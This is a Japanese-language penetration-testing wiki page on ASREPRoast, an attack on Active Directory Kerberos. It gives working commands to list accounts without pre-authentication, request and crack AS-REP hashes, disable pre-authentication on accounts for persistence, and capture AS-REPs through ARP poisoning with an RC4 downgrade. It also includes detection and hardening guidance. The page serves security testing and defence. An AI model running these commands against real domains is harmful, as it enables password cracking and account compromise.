# ASREPRoast

{{#include ../../banners/hacktricks-training.md}}

## ASREPRoast

ASREPRoastは、**Kerberos の事前認証が必要**属性を持たないユーザーを悪用するセキュリティ攻撃です。基本的に、この脆弱性を悪用すると、攻撃者はユーザーのパスワードなしでドメインコントローラー（DC）にユーザーの認証を要求できます。するとDCは、ユーザーのパスワードから導出された鍵で暗号化したメッセージを返します。攻撃者はこれをオフラインで解読し、ユーザーのパスワードを特定しようとします。

この攻撃に必要な主な条件は次のとおりです。

- **Kerberosの事前認証が無効**：標的ユーザーでこのセキュリティ機能が有効になっていないこと。
- **ドメインコントローラー（DC）への接続**：攻撃者は、要求を送信して暗号化されたメッセージを受信するために、DCへのアクセスが必要です。
- **任意のドメインアカウント**：ドメインアカウントがあれば、LDAPクエリを通じて脆弱なユーザーをより効率的に特定できます。アカウントがない場合、攻撃者はユーザー名を推測する必要があります。

#### <span class="translation-source-anchor" id="enumerating-vulnerable-users-need-domain-credentials"></span>脆弱なユーザーを列挙する（ドメインの認証情報が必要）

```bash:Using Windows
Get-DomainUser -PreauthNotRequired -verbose #List vuln users using PowerView
```

```bash:Using Linux
bloodyAD -u user -p 'totoTOTOtoto1234*' -d crash.lab --host 10.100.10.5 get search --filter '(&(userAccountControl:1.2.840.113556.1.4.803:=4194304)(!(UserAccountControl:1.2.840.113556.1.4.803:=2)))' --attr sAMAccountName
```

#### <span class="translation-source-anchor" id="request-as_rep-message"></span>AS_REPメッセージを要求する

```bash:Using Linux
# Installed package entrypoint (same logic as GetNPUsers.py)
impacket-GetNPUsers -no-pass -usersfile usernames.txt -dc-ip <dc_ip> <domain>/ -format hashcat -outputfile hashes.asreproast
# Use domain creds to LDAP-enumerate roastable users and request them
impacket-GetNPUsers <domain>/<user>:<pass> -request -format hashcat -outputfile hashes.asreproast
# If you are running directly from the examples/ directory
python GetNPUsers.py -no-pass <domain>/ -usersfile usernames.txt -format hashcat -outputfile hashes.asreproast
```

```bash:Using Windows
.\Rubeus.exe asreproast /format:hashcat /outfile:hashes.asreproast [/user:username] [/aes]
Get-ASREPHash -Username VPN114user -verbose #From ASREPRoast.ps1 (https://github.com/HarmJ0y/ASREPRoast)
```

> [!WARNING]
> Rubeusはデフォルトで**RC4**を要求するため、イベントID **4768**には通常、**事前認証タイプ 0**と**チケット暗号化タイプ 0x17**が表示されます。**`/aes`** を追加した場合（または標的でRC4が無効になっている場合）は、代わりに**AESの暗号化タイプ**が使われると想定してください。<sup>[[2]](#references)</sup>

#### <span class="translation-source-anchor" id="quick-one-liners-linux"></span>Linux向けの簡単なワンライナー

- まずKerberos userenumで（漏えいしたビルドパスなどから）標的候補を列挙します：`kerbrute userenum users.txt -d domain --dc dc.domain`
- NetExecを使えば、有効な認証情報なしでユーザー名リスト全体をローストできます：`netexec ldap <dc> -u users.txt -p '' --asreproast out.asreproast`<sup>[[3]](#references)[[4]](#references)</sup>
- 認証情報がある場合は、NetExecにLDAPを照会させ、ロースト可能なアカウントをすべて要求させます：`netexec ldap <dc> -u <user> -p '<pass>' --asreproast out.asreproast [--kdcHost <dc_fqdn>]`<sup>[[3]](#references)</sup>
- 出力が **`$krb5asrep$23$`** で始まる場合は、Hashcatの **`-m 18200`** でクラックします。**`$krb5asrep$17$`** または **`$krb5asrep$18$`** で始まる場合は、Johnの **`--format=krb5asrep`** を使うのがおすすめです。<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="cracking"></span>クラッキング

AS-REPローストがすべてRC4だと決めつけないでください。最新のツールでは、要求またはネゴシエーションされた暗号化タイプに応じて、**RC4**（`$krb5asrep$23$`）または**AES**（`$krb5asrep$17$` / `$krb5asrep$18$`）が返されます。**`hashcat -m 18200`** は**etype 23**用です。一方、**John**は**17/18/23**に対して、`krb5asrep`を直接処理します。<sup>[[1]](#references)[[2]](#references)</sup>

```bash
john --format=krb5asrep --wordlist=passwords_kerb.txt hashes.asreproast
hashcat -m 18200 -a 0 hashes.asreproast passwords_kerb.txt # RC4 / etype 23
```

### <span class="translation-source-anchor" id="persistence"></span>永続化

**事前認証を不要にする**：**GenericAll**権限（またはプロパティを書き込む権限）を持つユーザーに対して。

```bash:Using Windows
# Toggle DONT_REQ_PREAUTH on (run it again to toggle it back off during cleanup)
Set-DomainObject -Identity <username> -XOR @{useraccountcontrol=4194304} -Verbose
```

```bash:Using Linux
# Enable ASREPRoastability
bloodyAD -u user -p 'totoTOTOtoto1234*' -d crash.lab --host 10.100.10.5 add uac -f DONT_REQ_PREAUTH 'target_user'
# Cleanup
bloodyAD -u user -p 'totoTOTOtoto1234*' -d crash.lab --host 10.100.10.5 remove uac -f DONT_REQ_PREAUTH 'target_user'
```

### <span class="translation-source-anchor" id="detection-and-hardening"></span>検知と強化

**事前認証なしのAS-REPリクエスト**が成功すると、DC上に`Status=0x0`および`PreAuthType=0`を含む**4768**イベントが記録されます。これはリクエストがあったことを示すものであり、誰かが応答をクラックした、またはアカウントを侵害した証拠ではありません。検知条件にRC4を必須としないでください。`TicketEncryptionType=0x17`は暗号化の弱さを示す有用なシグナルですが、攻撃者はAESを要求できます（イベントログ上の値は`0x11`/`0x12`）。2025年1月14日以降の累積更新プログラムが適用されたWindows Server 2016以降では、イベント4768のバージョン2に`ClientAdvertizedEncryptionTypes`、アカウント/DCがサポートする暗号化タイプ、および利用可能なキーも記録されます。<sup>[[5]](#references)</sup>

実用的なハンティングでは、アカウントにAESキーがあるにもかかわらず、クライアントがRC4のみを広告しているケースにフラグを立て、その後、複数の事前認証なしユーザーに対する同一送信元IPからの集中したリクエストを関連付けます。すべての`PreAuthType=0`イベントでアラートを出すのではなく、正当な例外をベースライン化してください。

送信元を特定するには、`IpAddress`フィールド（`::ffff:`形式でマッピングされたIPv4を含む場合があります）を正規化し、その時間帯を4769のサービスチケットイベントまたは5140の共有アクセスイベントと照合します。これらのイベントには、同じアドレスからアクティブだったアカウント名が記録されている場合がありますが、事前認証なしのAS-REPリクエストには、認証済みアカウントは必要ありません。共有ホスト、NAT、プロキシ、複数のセッションがあるため、IPアドレスが一致しても、AS-REQを送信した人物やアカウントを**特定することはできません**。関連アカウントは調査の手掛かりとして扱い、エンドポイントまたはネットワークの証拠で裏付けてください。<sup>[[5]](#references)[[7]](#references)[[8]](#references)</sup>

根本的な対策は、厳密に必要としないすべてのユーザーで**Kerberos事前認証を要求しない**設定を解除し、漏えいしたアカウントのパスワードを変更することです。例外を削除できない場合は、長くランダムに生成したパスワードを使用し、権限を最小限にしてください。RC4を無効にすればクラックのコストは上がりますが、AESのAS-REP応答もオフラインでクラック可能なため、ロースト可能性はなくなりません。<sup>[[2]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="asreproast-without-credentials"></span>資格情報なしのASREPRoast

オンパス攻撃者は、通常の事前認証を伴うAS交換中に返されるAS-REPを取得し、その暗号化部分をオフラインクラック用の形式に変換できます。従来のASREPRoastingとは異なり、`DONT_REQ_PREAUTH`は必要ありません。ただし、実際にKerberos交換を傍受できたアカウントのみが対象になります。**ASRepCatcher**は、デフォルトで一方向のARPポイズニングによってその位置を確保します。または、`--disable-spoofing`を指定して、別のMitM手法で取得したトラフィックを処理できます。<sup>[[6]](#references)</sup>\
資格情報なしで実行できる関連手法で、事前認証なしのプリンシパルから**TGT**ではなく**サービスチケット**を取得する方法については、[Kerberoast](kerberoast.md)を参照してください。

`relay`モードでは、[ASRepCatcher](https://github.com/Yaxxine7/ASRepCatcher)が傍受したAS-REQを転送し、双方が引き続き許可している場合は**RC4**を強制します。`listen`はパケットを変更しないため、クライアントとDCがネゴシエートした暗号化タイプをそのまま取得します。可能であれば、サブネット全体に影響を及ぼすのではなく、`-t`/`-tf`を使ってポイズニングの範囲を限定してください。<sup>[[6]](#references)</sup>

```bash
# Actively acting as a proxy between the clients and the DC, forcing RC4 downgrade if supported
ASRepCatcher relay -dc $DC_IP

# Disabling ARP spoofing, the mitm position must be obtained differently
ASRepCatcher relay -dc $DC_IP --disable-spoofing

# Passive listening of AS-REP packets, no packet alteration
ASRepCatcher listen

# Scope targets and save directly in Hashcat format
ASRepCatcher relay -dc $DC_IP -t 192.168.1.0/24 -outfile hashes.asreproast -format hashcat
```

---



---

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [AS-REPロースティング – ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/as-rep-roasting-using-rubeus-and-hashcat)
- [2] [AES AS-REPのロースト – MWR CyberSec](https://mwrcybersec.com/roasting-aes-as-reps)
- [3] [NetExec Wiki – ASREPRoast](https://www.netexec.wiki/ldap-protocol/asreproast)
- [4] [0xdf – HTB Bruno（AS-REP roast → ZipSlip → DLL hijack）](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [5] [Microsoft – イベント4768：Kerberos認証チケットが要求されました](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4768)
- [6] [Yaxxine7 – ASRepCatcher](https://github.com/Yaxxine7/ASRepCatcher)
- [7] [Microsoft – セキュリティ イベント 4769](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4769)
- [8] [Microsoft – セキュリティ イベント 5140](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-5140)
{{#include ../../banners/hacktricks-training.md}}
